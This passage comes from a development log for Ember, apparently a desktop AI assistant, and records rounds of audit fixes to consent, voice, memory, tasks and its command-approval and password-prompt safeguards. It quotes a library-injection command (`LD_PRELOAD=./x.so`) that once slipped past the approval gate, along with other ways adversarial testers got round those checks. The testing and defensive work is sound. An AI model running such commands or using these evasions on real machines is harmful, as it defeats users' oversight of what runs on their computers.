request and that the idle tidy sends up to 40 facts up to 6 times a day (memory-5, memory-9).
`FEATURE_CONSENT_VERSION.extensions` went from 2 to 3: the card for a plugin from Copilot's built-in marketplace no
longer says the user added that marketplace (integrations-4), so installed extensions are agreed to again once.
`CONSENT_VERSION` stays 7, and `FEATURE_CONSENT_VERSION.provider` stays 1 on purpose: a bump would take every agreed
provider back to Copilot until the user agreed again.

**Departures.** None from §2. One earlier §10 entry is superseded: M8's Hard blocks (M8.3) said that while a polkit,
keyring, sudo or pinentry prompt is open or focused Ember doesn't read it, takes no screenshots and won't type. Now,
while GNOME Shell's own password prompt is up (or the shell can't be looked through), Ember reads, sends and does
nothing (`Perception.promptOpen` gates `quickContext`, `describe_screen`, `perceive_window`, tier-1 steps, `open_app`
and `list_windows`), as CLAUDE.md states. A polkit agent's own X11 window on other desktops still only blocks
screenshots and the borrowed keyboard while it has focus.

**Left.** Partly fixed: the route after re-agreeing to consent and the provider card's wording (first-run-4, -10,
safety-privacy-8, integrations-2, -13: rewording the provider card needs a `FEATURE_CONSENT_VERSION.provider` bump);
Browse fetching the built-in marketplace before extensions are agreed to (integrations-4); Task activity's image
wording and auditing the conductor's `describe_screen` and quick context (safety-privacy-6); npm.yml skipping a tag
run without publish credentials (install-docs-2); an hourly retry of a failed update check, which would break the
once-a-day promise, and a per-install update line (install-docs-11; the line is fixed in the second round, below);
a microphone picker (voice-listening-v2); idle
CPU still above docs/ASSISTANT.md §3's 3 % and PSS about 505 MB against its 400 MB (rp-4); a first status read that
can still wait about 5.7 s on a hung pyatspi import (rp-1); Stop speaking on the bubble (voice-speaking-5); a native
`generate()` that can't be interrupted, so a cut-in still waits for the piece being made (voice-speaking-10); and
which Kitten voices to offer, with samples of the optional voices before download (voice-speaking-7). Skipped: showing
which memories shaped an answer (memory-10), a feature that needs its own design. Native validation: the new-version
notification's click on real notification servers; the npm launcher's attached `ember doctor` on Windows and macOS; on
a real RHEL 8 GNOME on Xorg session, whether a shell modal moves X focus, and the cost of `shell_overlays` now that it
runs on every read; Ask's place beside the bubble and its X input shape, which no CI job with a compositor covers; and
run-marker-live.test.ts, which failed once in eight runs before it was made to poll. Owner decisions: whether to skip
the steps after re-agreeing to consent; whether "be quiet", "shut up" and "that's enough" only hush; Cinder's flame at
about 6 fps between fidgets; keeping local minidumps; whether Forget my voice keeps `words.json`; whether the release
job publishes as a prerelease titled "(beta, unsigned)" while builds are unsigned; and whether npm.yml should fail a
tag run that can't publish.

### Product audit fixes, second round (2026-11-08)

Each of round one's 13 areas was rated again at a478f2e by two readers working apart: a re-rater, who scored it afresh
from the code and the live app (Xvfb with the mock model, the built pages in Chromium) and listed what was still
wrong, and an adversarial challenger, who tried to break each of round one's fixes and looked for regressions they had
caused. Their scores, before and after, are in the PR. Their 141 items (new findings, regressions and round one's
partly fixed ones) went into 13 packages, one per area, in three lanes merged at 4bd78a3: A (first run; models,
providers, extensions and projects; Home; accessibility and copy; install and docs), B (memory; listening; speaking;
the companion and Ask) and C (commands, WSL and SSH; safety and privacy; reliability and platform; tasks and
approvals). 108 are fixed, 17 partly and 14 skipped; 2 were already fixed by an earlier round-two commit
(install-docs-r1 by dbf0d2a, accessibility-visual-r2 by 530d1f2). Each fix is pinned by unit, renderer or source
tests, and UI changes were checked in real renders.

**Regressions.** The re-raters and challengers found regressions that round one had brought in; all are fixed here.
Three were P1: after Not now, focus on Agree let a second or held Enter agree to the consent (first-run-c1-1);
memory-v1's answers in code swallowed ordinary requests that began with forget, remember or keep in mind while memory
was off (memory-c1-1); and the loop read-through took a `NAME=value` word after `then` or `do` for the program, so
`if true; then LD_PRELOAD=./x.so ls; fi` ran without a question and a download inside an `if` went unrecorded
(commands-remote-c1-1). Four were P2: Back from the provider step switched off a provider already in use
(first-run-c1-2); Listen once's wait for the end of speech sent a TV's or a colleague's words after 20 s
(voice-listening-c1-1); Stop speaking cut off the answer with the voice (voice-speaking-c1-1); and the language check,
piece by piece, sent English that named La La Land to another voice, or to none and reported speech failing
(voice-speaking-r1). Others: Home's wait never ended for a turn that wrote nothing (home-c1-1); hidden empty live
regions kept screen readers from hearing Home's status lines (accessibility-visual-c1-1); the trailing-word hold
joined nearby talk (voice-listening-c1-2); the first sentence was cut after "is going" or inside a link, and a
heading's lookbehind cost seconds on a long answer (voice-speaking-r2, -r4); negated words counted as asking for a
command (commands-remote-c1-2); the preference rule closed unrelated preferences (memory-r1); the shell-prompt check
failed open on errors and timeouts (safety-privacy-r1); a GNOME logout read as a crash at the next login, and Check
again's fresh probe held the main process for 5 s on a hung import (reliability-performance-r1, -r2); and a local
server's retries flipped the status every minute, while a restart forgot a newer version already found
(integrations-c1-2, -r6).

**First run, Home and the companion.** First run names the user's own provider while it connects or fails, a provider
step that opens with it in use shows it as in use (only "Use GitHub Copilot instead" turns it off), and the hello and
Home's connect button name the service that can't be reached (`hello()`, `connectLabel`). The consent's Agree and Quit
Ember ignore a press for `AGREE_ARM_MS` (500 ms) and Not now focuses its note (M8.8); Sign in and Cancel survive a
double Enter. Home no longer guesses when the conversation's turn ends: `AgentHost.conversationTurn` (idle, thinking
or slow, from `TurnWatch`'s `onChange`, the bubble's stall, the queue, held requests and the connection waits, pushed
on `IPC.conversationTurnChanged`) drives the composer's wait and the status panel, replacing Home's 10 s timer, and
while the turn is slow the settings key lands on Stop response (`keysLanding`). Every polite live region in Home stays
mounted while empty (one `:is([role="status"], [aria-live]):empty` rule), Send, Stop response and Copy use
`aria-disabled` while pending, and `idleWord` names the service in use. The Ask box stacks over or under the bubble
where it fits beside neither (it covered the bubble in 11 and 9 of 14 live openings at two screen and text sizes, and
now in none of 56 across four); main tells the overlay where the open box is (`EmberState.askBox`), so a later bubble
keeps off it, a question already shown never moves (`askKeepOff`), and one with no room moves the box aside once,
inside the Confirmer's 500 ms arming. The no-compositor corner card (M1.3) draws keys as keycaps (`stepParts`),
`questionHoldsListen` was to keep Listen once's Cancel listening (it changed nothing, since a question still ends the
listening: see the third round, below), and the Ask field keeps a long paste whole with Home's count.

**Voice.** While Voice Match is taught, `VoiceEngine.stopsOnly` takes a spotted bare name or "Hey Ember" as a stop
candidate confirmed from the transcript (`saidWakeStop`), so the spoken kill phrase (M5.3, M8.9) works there on the
real models: 48 of 48 stops while teaching, 0 of 56 on clips that aren't one, on WASM and the C API. Listen once waits
past 8 s only for speech 10 dB over the window's first second (a TV alone now ends it at 8 s, 6 of 6) and puts the
deadline 0.4 s later, once, for the VAD's onset lag; the 0.9 s hold joins only a continuation within 6 dB of the held
part (room talk joined 12 of 18 times, now none). Stop speaking silences only the voice (`answerHushed`), so the whole
reply reaches the bubble, Home and the transcript. An answer's language is decided once from its first 60 letters
(`AnswerLanguage`, `VoiceService.speak()`'s `lang`), and `speechLanguage` ignores capitalised name runs and needs two
different stopwords (English kept 57 of 59 times, was 51; foreign found 23 of 25, was 16). The first-sentence cut no
longer uses to, for, from or with and checks Markdown at each cut, `sentenceEnds` scans only past what was said (6,000
characters stream in 12 ms; they took about 30 s), Hear Ember answers once its sample is heard
(`VoiceService.sample()`), Kitten is timed again by itself, once a session, at a request 5 minutes after a too-slow
timing (`KITTEN_RECHECK_MS`), and `spokenText` says hearts, durations, bare addresses and bare-line lists for the ear.

**Tasks, safety and commands.** `run_command`'s questions quote the user's own words (`Question.taskLine`) under a
command they didn't ask for or in a steered task. A task whose question went unanswered says "No answer in time" on
its card and in Home, whose Task activity offers its Try again, and Stop everything clears it
(`TaskManager.dismissFailures`). A said or typed "try again" does what the card's Try again does: `askedWith` also
returns `partWay`, the old card goes, what the user agreed to goes with their words, and `retryRequest` and
`retriedWords` take more ways of asking. The helper's fatal answers point to the setup check, "stop typing", "abort"
and "no, stop" stop at once (M8.9), and a limit of one reads "1 step a minute" (M8.1). Safety (M8.3): a GNOME Shell
prompt check that fails or times out, or a desktop the helper can't list, counts as `unchecked` and fails closed, so
reads, the request's context, `describe_screen`, screenshots, tier-1 steps and the borrow stop, and Ember says it
couldn't tell. Send screenshots for tasks is read at every look (`picturesAllowed`), so turning it off stops a task at
work. The quick context sent with every request (M6.2) carries only the window the user is in; other windows' titles
go only through `describe_screen`, as "Before Ember starts" says. Commands (M12): `unwrap()` judges `NAME=value` after
`then`, `elif`, `else`, `do`, `if`, `while`, `until`, `!` and `time` as assignments, keeps an unwrapped program's
redirections and pipe fetch and gives it `simple()`'s control-character and WSL interop checks; `IFS` before `read` is
temporary; negated clauses never count as asking; removal, `crontab -r`, a reset to another ref, `rm *` and a folder
after a `cd` are said as they are; and `PathFact.dir` with `Finding.inFolder` and `standingFindings()` make a copy
into an existing folder ask only about the file it would replace, on the PC and in the remote's gate (WSL not yet).
The command window forgets its page's size on close, the worker persona runs a venv's programs by path, a long SSH
question gets a taller card, and `EAI_AGAIN` counts as the network's.

**Models, extensions, memory and reliability.** Projects keeps its files, request, answer and unapplied diff through
reconnects (`projectAfterStatus`); main and Home forget them together (`project:forgot`) only at sign-out, an account
change and LOCKDOWN, and a previous answer is never sent to another service or account. Check again under a model
provider reconnects to it and never names a GitHub sign-in (`checkAgain`). A remote own provider reads "Using <host>",
since it isn't probed at a start, and the setup check warns when it has no key (M9.3); a local server that is off is
asked about as such and its retries leave the status still; reconnect and stopped-task words name the service in use
(`reconnectWords`); browse failures say why; Updates keeps a newer version across a restart (`updates.told`); and the
extensions agreement can't travel in a Home settings change (`settingsFromHome`, `withOwnExtensions`). Memory:
`memoryAsk` answers in code only a whole request to forget something about the user, and a remember request while
memory isn't in force gets Ember's own note after the answer (`rememberNote`); `preferenceChanged` needs the same
thing in the same place; learned and forgot lines change in place on Undo and say what holds again; the guard refuses
18 more secret phrasings (none of 1,754 benchmark texts changed verdict); Undo works while memory is off; and Settings
› Memory says when memory.json can't be read or saved. Reliability: Linux's `AppLifecycle.sessionEnd` is
`display-gone`, so a quit without will-quit and Xlib's IO error handler (`watchDisplayGone`, handing on to GTK's) end
the session cleanly (10 of 10 killed X servers left no run marker, where the quit path alone left one in 3 of 6 and
the IO handler alone in 5 of 8; a crash still leaves it). `SystemPlatform.lookAgain` joins the background pyatspi look
(main's worst stall during Check again went from 5,019 ms to 10 ms); the rest-time health watch and the frame loop run
on `performance.now()`, so a clock set back neither stops the checks nor holds 60 Hz; and Home's still characters
aren't drawn while Home is behind the focused window (`homeFrameGap`: the whole tree 9.2 % of a core against 11.6–12.9
% with Home open).

**Install and docs.** A tagged README can no longer say its own version isn't out: §15 step 1 replaces the Download
line in the commit that is tagged, and `release.mjs` refuses such a README (`readmeProblems()`), first of all in the
tag's checks job (`--readme`). The README says Kokoro and Supertonic are Windows and macOS voices, how to start the
AppImage, each OS's keys and where the log is. The npm launcher answers `--help` and Linux's no-display case itself
and removes older cached versions only after the new one has started; Updates says how to update each kind of install
(`installKind()`). CHANGELOG.md's 0.1.1 audit section now says what both rounds ship.

**Consent and departures.** No consent version changed (`CONSENT_VERSION` 7; `FEATURE_CONSENT_VERSION` as round one
left it): the narrower quick context sends what "Before Ember starts" already says, and the fixes that would change
agreed words are left to the owner. No departure from §2: every package's notes say so, and no change reaches a §2
decision. Round one's change to M8.3's §10 entry stands, and now also holds when the shell can't be asked, which round
one's check let through on an error or a timeout.

**Left.** Partly fixed (17): a Try again on Home's Problem row that keeps the bubble's retry rule (home-7,
reliability-performance-c1-1); "Copilot stopped unexpectedly…" and the file-watcher lines under an own provider
(integrations-v1; fixed in the third round, below, but for the setup check's row); a remote own provider that isn't
probed at a start (integrations-1); a failing save not said on the "Ember learned" line, no Undo for a forgotten
learnt word, and `forget_memory`'s reply not saying what holds again (memory-r2, -7, -12); changed values with no
shared predicate (memory-4); Stop speaking on the bubble, why the voice changed outside Settings › Voice, and
fractions and phone numbers (voice-speaking-5, -6, -2); X11 authentication prompt windows and a step asked about
before the prompt check refuses it (safety-privacy-3; the second fixed in the third round, below); awake rest with
Home closed at 7–10 % of a core (about 14 % listening) against docs/ASSISTANT.md §3's 3 % (rp-4); a typed "never mind"
(tasks-approvals-v2); npm.yml passing a tag run that can't publish, a sooner update retry and CLAUDE.md's "RPMs"
(install-docs-2, -11, -c1-2; the last fixed in the third round, below). Skipped (14): the route after re-agreeing and
the provider card's wording (first-run-4, -10, integrations-2, -13, safety-privacy-8); browsing marketplaces before
the extensions card (integrations-i2); which memories shaped an answer (memory-10); a microphone chooser
(voice-listening-v2); an uninterruptible native `generate()` (voice-speaking-10); the Ask box's clickable margins on
Windows and macOS (companion-4); the task card's screenshot words and auditing `describe_screen` and the quick context
(safety-privacy-6; the card's words fixed in the third round, below); the first window's 5.7 s wait on a hung pyatspi
import (rp-1); the guard phrasings, done by memory-1 (safety-privacy-1); and folding 0.1.1's older dated sections into
its feature sections (install-docs-4). Found on the way: the Ask chip's count of other windows is now always 0
(`ask-sees.ts`, `chips.ts`); the cards' screen-reader prefix still says "Stopped: " for an unanswered question (fixed
in the third round, below), and Home's timeline end rows read "Stopped: Stopped"; WSL's inspect script reports no
folders; the handle says "Copilot problem" while Ember reconnects by itself (fixed in the third round, below); Listen
once judges talk that starts after its first second as the user's, and the hold sends the half when the user's own
rest is over 6 dB softer; at 800×600 with Larger text the Ask box and a question still overlap; closing Home between
agreeing to a provider and its test leaves it on unverified, and the provider step repeats its no-keyring sentence; a
reminder due in a composer turn that wrote nothing ends it with "Reply received."; the "Ember learned" line doesn't
say what a new fact replaced, the "Remember that…" note isn't spoken, and first run's about-you lead still says
answers are kept once memory is on; a foreign reply's unaccented first word ("Claro.") is still said by Kitten, and
Kitten can play over a system voice; the card still counts "uninstall lodash" as naming `npm install lodash`, and a
VPN-only name with split DNS off is forgotten as a typo (commands-remote-6); after a restart that follows a look
finding Ember current, Updates says "Ember checks once a day…" rather than that it is up to date; the RPM's
`ember --help` names Ctrl+Alt+E, which Ember may not hold (fixed in the third round, below); the activity journeys
pass untested during local hour 0; and `scripts/perf/footprint.mjs` has no awake-rest budget (it has one since the
third round, below). Before 0.1.1 is tagged, the README's Download line and From npm's note must change in the tagged
commit (§15 step 1), or the release is refused. First run's follow-up that Home's Check again names a GitHub sign-in
under a failing own provider was written before integrations-c1-1 merged beside it; at 4bd78a3 `checkAgain` covers it.

**Native validation and owner decisions.** Still to check natively: screen readers on Home's now-mounted status lines,
the stalled turn and the new Try again and "No answer in time"; on RHEL 8.4 GNOME 3.32, how often `shell_overlays`
answers incomplete or times out without a GPU (every read now fails closed on it), which path a real logout takes, and
Mutter with the Ask box's margins and Home's paused characters; the AT-SPI el8 suites, the eval with gedit and
platform-python 3.6; the Windows and macOS spotters on "Ember, stop" while teaching; the loudness rules with real
microphones and a real TV; a question during Listen once on real hardware; language routing with real foreign system
voices, and the wait of up to 60 letters before an answer that looks foreign is spoken; Check again against a real
Ollama or LM Studio; real sshd, WSL and Windows and macOS command paths, and the first command's fit in Consolas and
SF Mono; the Mac's Accessibility-permission message, which `toolFailure` matches by its text; and `installKind()` and
the npm launcher in real packages. For the owner: the route after re-agreeing; rewording the provider card (a
`FEATURE_CONSENT_VERSION.provider` bump); browsing marketplaces before the extensions card; probing a remote provider,
and naming the Copilot runtime to someone using their own; giving requests other windows' titles back with a
`CONSENT_VERSION` bump; X11 authentication prompt windows; memory's predicate names (a
`FEATURE_CONSENT_VERSION.memory` bump); a listening earcon (§6); which words only hush, and whether a typed "never
mind" stops every task; Kitten's voices; "do it again" after a finished task, and whether every question, not only an
unasked or steered one, quotes the user's words; a `for` loop using its variable as a file, and reading through a
stock venv `activate`; the corner card growing to 640 px for any question; the awake resting frame rate
(`RESTING_FRAME_MS`); "Set up voice in Settings…" on every Ask opening; Home's composer sending on Enter; and the
release's prerelease title, signing, npm.yml and a sooner update retry (an `UPDATES_CONSENT_TEXT` bump).

### Product audit fixes, third round (2026-11-08)

After round two each area was rated again at bc4f0ce in the same way, by a re-rater and an adversarial challenger
working apart. Their scores out of 10 (re-rater, then challenger) were: memory 7.5 and 7.0; commands, WSL and SSH 9.0
and 7.6; listening 8.2 and 7.7; reliability and platform 8.2 and 7.8; first run and setup 8.5 and 8.2; Home 8.4 and
8.1; speaking 8.4 and 8.1; safety and privacy 8.8 and 8.4; models, providers, extensions and projects 9.0 and 8.5;
install, docs and developer experience 8.8 and 8.5; the companion and Ask 8.8 and 8.5; tasks and approvals 9.0 and
8.5; and accessibility and copy 9.2 and 8.9. What they left (round two's partly fixed items, the new findings that
survived the challenge, the challenger's misses, and the integrator's notes that gave a cause shared by several areas
to one package) made 128 items, 1 P1, 40 P2 and 87 P3, of which 30 were regressions that round two had brought in.
They went into 13 packages, one per area, worked one after another in six lanes, each fix with a test seen failing
first: D (commands, WSL and SSH; accessibility and copy), E (memory; Home), F (first run; models, providers,
extensions and projects), G (listening; install and docs; safety and privacy), H (reliability and platform, which
owned the accessibility helper's can't-run wording for every area that reported it; tasks and approvals) and I (the
companion and Ask; speaking). They merged at db55151, D first and then E, H, I, F and G. The packages reported 127
items, one of them found on the way (commands-remote-r3-x1): 87 are fixed, 9 partly and 31 skipped, 5 of those because
another lane did them. UI changes were checked in real renders, and the listening and speaking changes on the real
models.

**Regressions.** All 30 are fixed (a few are one problem that several areas reported). The P1: round two's into-folder
rule let `cp --parents src/a.txt ~/backup`, and a Mac's own `cp -R build/ ~/Documents`, which don't land at
folder/name, replace files in a folder that was there without a question; they ask again on this computer, a Mac and
an SSH computer's gate ("Replaces files in ~/Documents if they exist.", commands-remote-c2-1). The P2s: the widened
memory guard refused ordinary codes ("backup exit code 255", "our office ZIP code is 90210"), which blocked Projects
requests and files and task views (memory-r6); a reconnect's account check left focus on the memory switch, where
typing on turned memory off (memory-c2-1); Home said "Ember didn't write a reply" after a model error, and at once
after Stop everything or a reconnect while the reply was still coming (home-r2-1, -r2-2); a failed or abandoned edit
of a provider already in use on first run switched it off (first-run-r2-1); Listen once threw away a long request
begun in its first second (voice-listening-r2-1); a short English reply to a request naming a French or Spanish title
in lower case wasn't spoken (voice-speaking-r2-1); the fail-closed shell check worded a helper that can't run at all,
macOS without its Accessibility permission included, as not knowing whether a password prompt was open and said to try
again (reliability-performance-r2-1, -c2-2, with safety-privacy-r5, -c2-1 and tasks-approvals-r5); and Updates' RPM
line, a bare `sudo dnf upgrade`, left Ember as it was (install-docs-r2-2, also reported as accessibility-visual-c2-2
and integrations-r2-4). The P3s were slips in what Ember says or when: the corner card's stray " · ", "You didn't ask
for this." beside "don't forget to", a Listen once that a question ended without a word, Ask's count, the box moving for
a wake and throwing an answer across the screen, an unanswered card's screen-reader prefix, the bubble's Stop told in
Home as no reply, "can't connect" when only a model name was missing, the "won't keep this" note after any remember,
"Provider problem" while the runtime restarts, the data list's "a model service I can't tell yet", a timed-out note
promising Try again on a finished task, and an accented name holding back an English answer (accessibility-visual-r2-2,
commands-remote-r2-1, companion-r2-2, -r2-3, -r2-5, -c2-3, -c2-4, home-c2-2, integrations-c2-2, memory-r8,
reliability-performance-c2-3, safety-privacy-r6, tasks-approvals-c2-2, voice-speaking-r2-2).

**First run, Home and the companion.** The consent step's short form names the recipient from the same answer as its
full text (`modelDestination`; first-run-r2-2, M8.8). An edit to a provider in use is checked as typed before it
replaces anything: `provider:test` takes a zod-checked draft and sends its one model-list GET to the draft's agreed
host only, saving nothing, and a failed or overtaken check says "Nothing has changed: I'm still using <host>."
(first-run-r2-1). Main tells Home a turn has ended a microtask after the lines and the Stop-everything message that
end it (`AgentHost.turnChanged`), a request counts as answering from its first wait until it is queued, and the turn
is pushed as `{ turn, ended? }` (`ConversationTurnChange`), so Home says how a turn ended instead of guessing
(home-r2-1, -r2-2, -c2-2). A typed "stop" gets through while Ember waits to reconnect (`composerSendRefusal`, M8.9;
home-c2-1), the line under Stop response reports a stalled Ask box or spoken request (home-r2-3), and a Problem line
names Models & connections with a way there (home-7, partly). Ask offers suggestions only through the pure
`askSuggestions`: none while a question is up, reply-bound ones (`follows` in predict.ts) only while their answer
shows, and main refuses a chip not offered (companion-r2-1, -c2-2). `BubbleOwner.holdForAsk` holds every presenter's
hide timer while the Ask box is on screen, and at least `ASK_AFTER_MS` after (companion-c2-1); an answer already shown
keeps its place (`askKeepOffKey`, companion-c2-4), and only the box's own Listen once moves the box (companion-c2-3).
The corner card (M1.3) puts each chord on its own line and the bubble keeps each chord whole
(accessibility-visual-r2-2, companion-r2-4); a control Home focuses for main shows its focus ring (`focusVisible`,
accessibility-visual-r2-1); and one `:where(html.content)` rule keeps every content window's empty status lines in the
accessibility tree, so a refused Allow, the approval hints and "Starting Ubuntu…" are announced
(accessibility-visual-c2-1). Ask's live region says "I can answer again." (companion-6).

**Voice.** Listen once (M5) measures speech still under way at its 8 s deadline against the room before that speech
began (the window's frames with no VAD speech, the VAD's 9-frame lag counted as the speech's own), not against its
first second. Speech begun in that second can't be told from talk resuming after a pause, so it is heard only up to
`MANUAL_DOUBT_MS` (12 s from the press) and is otherwise the room's, with nothing sent, and a request held for its
rest when the window ends is sent as it was (voice-listening-r2-1, -1, -3: 4 of 4 long requests heard whole on the
real models, and all 118 TV-at-the-press cases send nothing). While a screen reader runs, main sends the voice process
the phrases Ember's windows announce as Listen once opens (`LISTEN_ONCE_ANNOUNCED`), and the engine takes them off the
start of what it hears (`withoutAnnounced`; voice-listening-c2-1); the voice line says "Listening…" while the window
is open and the handle's badge "Listening" (-c2-2). A question still ends a Listen once, and its control now says so
(`LISTEN_CUT_BY_QUESTION`, companion-r2-2, companion-r1). Speaking: a request sets an answer's language only when it
is clearly in it (`requestLanguage`: three different short words outside quotes and names, and no word only English
writes), a message before a tool call decides nothing for those after it (`more`, passed to `AnswerLanguage.take`),
and accents count only outside names and clearly English pieces (voice-speaking-r2-1, -r1, -r2-2). `spokenText` drops
a marker left at a cut's edge (-c2-1) and says arrows and ranges (-2, partly); `sentenceCut` rescans only past ends
judged for good, so a 12,000-character table streams in about 5 ms instead of 20 s with identical pieces (-r4); a
comma-less first sentence is cut before a phrase's preposition (-r2); and plan lines after a colon end as a list (-3).
They were checked live with real Kitten through the C API.

**Tasks, safety and commands.** The accessibility helper's can't-work answers (`helperCantRun`: python3-pyatspi
missing, no session bus, macOS's Accessibility permission, an AX API or bridge that can't load or start, an
out-of-date helper) are `promptOpen` "helper": every read and step is still refused (M8.3), but the conversation, the
task (`HELPER_DOWN`) and the audit say the helper isn't working and that the setup check says why, while a timeout or
a restart keeps "try again" (reliability-performance-r2-1, -c2-2, safety-privacy-r5, -c2-1, tasks-approvals-r5, -8).
macOS lists the system's own windows from the window server without starting the provider
(`AxProvider.systemWindows`), so the prompt check runs before the permission, and the Linux helper picks up pyatspi
installed while it runs (reliability-performance-c2-1). The worker checks for GNOME Shell's prompt before it puts up a
question as well as before it acts (`promptRefusal`), and `shell_overlays` answers incomplete when the desktop lists
an app it can't hand over (safety-privacy-3, partly). A task's card and Task activity say when a read sent the model a
picture (the `picture` activity; safety-privacy-6, partly, M8.6), and Apps & privacy's data list follows where
requests go and is redrawn only when its words change (safety-privacy-r6, -r4). Tasks (M4.1): a kill-switch pull
reconnects only when extension tools were loaded or a server launched, and any reconnect hands the ended tasks' rows
to the next TaskManager (`TaskManager.history`, the 20 kept), so Task activity holds until quit
(tasks-approvals-c2-1); cards kept to be read wait while the user is away (main's `userAway`, polled every 5 s), and a
typed "try again" carries the task's words while its card offers Try again (tasks-approvals-4); the timed-out note
promises Try again only if the task can't finish without the answer (-c2-2); and an unanswered task reads "no answer
in time" in the conversation, in speech, in the cards' and the handle's screen-reader prefix (`cardStateWord`) and in
Home's last row (`rowWord`; tasks-approvals-r1, companion-r2-5). Commands (M12): `copyLike` no longer takes
folder/name for `cp --parents`, or for the target's own BSD `cp` with a source ending in a slash
(commands-remote-c2-1); a download keeps its mark through mv, cp, ln, install, rsync, redirects and tee, and when a
build tool, a test runner, `python -m` or `node -r` picks one up by name (`PipeState.carried`, `downloadsIfFile`,
`PROJECT_FILE`; -c2-2), on this computer, in WSL and in an SSH computer's gate; a negation counts only for the step it
governs, a step on what the words leave out keeps "You didn't ask for this.", and words that keep or leave something
out never announce, a tightening (-r2-1, -r3-x1); and the cards name the folder `rm *` and an unpack work in after a
cd (`folderWords`), say home paths from ~, say a loop's variable in words, and say what `npm prune`, `crontab` with a
file and `git reset --keep` or `--merge` do (-v1, -r2-3, -c2-3, -r1).

**Models, extensions, memory and reliability.** Projects no longer forgets its work on a "signed-out" status, which
with no GitHub sign-in also means the user's own provider is off or waits for its card; Sign out forgets it from its
own handler, and the lockdown still clears it (integrations-c2-1, closing integrations-r1). Check again carries main's
status reason, so it says "can't connect" only for the network (-c2-2); Models & connections points to the waiting
card, not to a GitHub sign-in (-c2-3); `friendlyError` and the marketplace messages read the native client's and git's
network failures as out of reach (-r2-1, -r2, -r2-3); the composer asks whether a local server is running (-r2-2); a
failed project request checks the provider, as a failed turn does (-r2-5); first run says "Using" for a remote host
(-r2-6); and under another service the runtime is "Ember's model connection" (`runtimeWords`, `lostWords`;
integrations-v1). Memory: the secret guard counts a code only for something that locks (all 64 look-alikes the
re-rater and the challenger probed are kept, and no verdict changed across 202 benchmark texts and 172,358 lines of
the repository) and refuses the commonest PIN and device-code phrasings (memory-r6, -1); no request lands on "I agree,
remember", which, like Work without asking's agree button, drops presses for `AGREE_ARM_MS` (memory-r7); a reconnect
parks focus on Memory's heading (-c2-1, -8); `memoryAsk` leaves the conversation's own words and mixed requests to the
conversation, adding `forgetNote` after a forget with more, answers "forget everything", "clear your memory" and a
capitalised name in code, and adds the "won't keep this" note only after a statement (-c1-1, -v1, -r8); a preference
closes only for another value of the same kind (`PREFERENCE_KINDS`, -r1); and an unreadable memory.json makes Home say
"Memory paused" (-r2, partly). Reliability: the handle says "Reconnecting…" (the Ask box "Reconnecting: I can't answer
yet") while the runtime restarts, and "Connection problem" or "Copilot problem" once it can't, never the provider's
(`idleWord`), and the conversation says when Ember gives up (reliability-performance-c2-3); `scripts/perf/footprint.mjs`
measures with the consent Ember asks for and fails past `--max-cpu` or `--max-pss` (rp-4, partly).

**Install and docs.** The npm launcher downloads with node:http and node:https through the proxy npm would use (npm's
https-proxy or proxy from npm_config_* or the .npmrc files, then HTTPS_PROXY or HTTP_PROXY, never for NO_PROXY's hosts
or loopback; https through a CONNECT tunnel), and a network failure is one sentence with what to do next (`cantReach`;
install-docs-r2-1, live through this sandbox's proxy to GitHub and its storage redirect). While it holds a version's
install lock it catches SIGINT, SIGTERM and SIGHUP, removes its work folder and the lock and exits with 128 plus the
signal, and the lock names its owner (pid and host), so a later launcher takes over one whose owner is gone (-c2-1). A
start that hands over to an Ember already running prunes nothing and says so (`startWatched`, `handedOver`; -c2-3,
partly). Updates names the file in every command, as code, takes only a plain-number version and is a polite live
region (`updateHowTo`; -r2-2, -i3), and keeps a known version through a failed or running look (`updateOut`, -c2-2).
The RPM's `--help` names no shortcut (-r2-3), STATUS.md points to these entries (-r2-4), and CLAUDE.md says
`npm run package` makes the RPM and the AppImage (-c1-2). CHANGELOG.md's 0.1.1 audit section says what all three
rounds ship.

**Merges.** Lane D went in as it stood; three of the five merges after it joined both sides. At 4f708ed lane F's
integrations-v1 named the runtime "my model connection" under the user's own provider, and lane H's
reliability-performance-c2-3 said Ember had stopped reconnecting once the runtime kept stopping, but matched only
Copilot's words, so taking both as written would have left "My model connection … I'm reconnecting" up for good under
a provider. `lostWords` now also returns the gave-up line and bubble for the service in use, host.ts's `problemNow`
changes the last reconnecting line, in either service's words, to the matching next line, and `Presenter.gaveUp` takes
the words that were shown, pinned by a new host test. At 7b3501c, where lanes H and I had each made an unanswered card
read "No answer in time: " to screen readers (tasks-approvals-r1, companion-r2-5), the overlay and the handle use lane
H's one `cardStateWord`. At db55151 Home's `renderRecipient` takes lane F's `destinationNow()` and keeps lane G's
update of Apps & privacy's copy of the line; agent-and-policy.md and DEVELOPING.md give both lane H's "helper" state
and lane G's check before a question, which in the code are the worker's one `promptRefusal()`; and
PRODUCT-EXPERIENCE.md's Listen once paragraph has lane G's early-start and screen-reader rules beside lane I's rule
that a question ends the listening. Between the merges, c0dd47c fixed lane I's chord test, on which CI's Windows job
stopped at 7b3501c: it read the bubble's source through a file URL's pathname, which Windows can't open, and now uses
`__dirname`.

**Consent and departures.** No consent version changed (`CONSENT_VERSION` 7; `FEATURE_CONSENT_VERSION` as round one
left it): the fixes that would change agreed words (the provider card, memory's predicate names, auditing each
request's context, a sooner update retry) are left to the owner. No departure from §2: every package's notes say so,
and no change reaches a §2 decision. Two changes only tighten rules that stood: words that keep or leave something out
never announce a command (§2 "Commands"), and the shell's password prompt is checked before a question as well as
before acting, with a desktop child the helper can't hand over counted as unchecked (M8.3, as round one's change to
its §10 entry has it).

**Left.** Partly fixed (9): WSL's move into a folder still reads "Replaces ~/Documents if it exists.", since its inspect
script reports no folder (commands-remote-r1; fixed in the fourth round, below); a failing save still shows "Ember
learned" and "Memory on", and the first
remember after a full disk claims success (memory-r2); a Try again on Home's Problem row, which needs its own route
under the bubble's retry rule (home-7); the npm handover message on a Mac and on Windows (install-docs-c2-3; the Windows
one fixed in the fourth round, below); a sooner
retry of a failed first update check, which would break the once-a-day promise (install-docs-11); X11 authentication
prompt windows (safety-privacy-3); auditing `describe_screen` and each request's quick context, which needs a
`CONSENT_VERSION` bump (safety-privacy-6); awake rest, listening in silence with Home open, at 11.3 % of a core and
758 MB (the listening process 384 MB) against docs/ASSISTANT.md §3's 3 % and 400 MB, since what is still drawn is the
first minute's fidgets and the blinks (rp-4); and phone numbers, fractions and "$5-10" (voice-speaking-2). Skipped (31):
five because another lane did them (accessibility-visual-c1-2, done by lane H's reliability-performance-c2-3 and, for
the rest, by lane F's integrations-v1; accessibility-visual-c2-2 and integrations-r2-4, done as install-docs-r2-2; and
the integrator notes accessibility-visual-i3 and integrations-i3); owner decisions: the route after re-agreeing
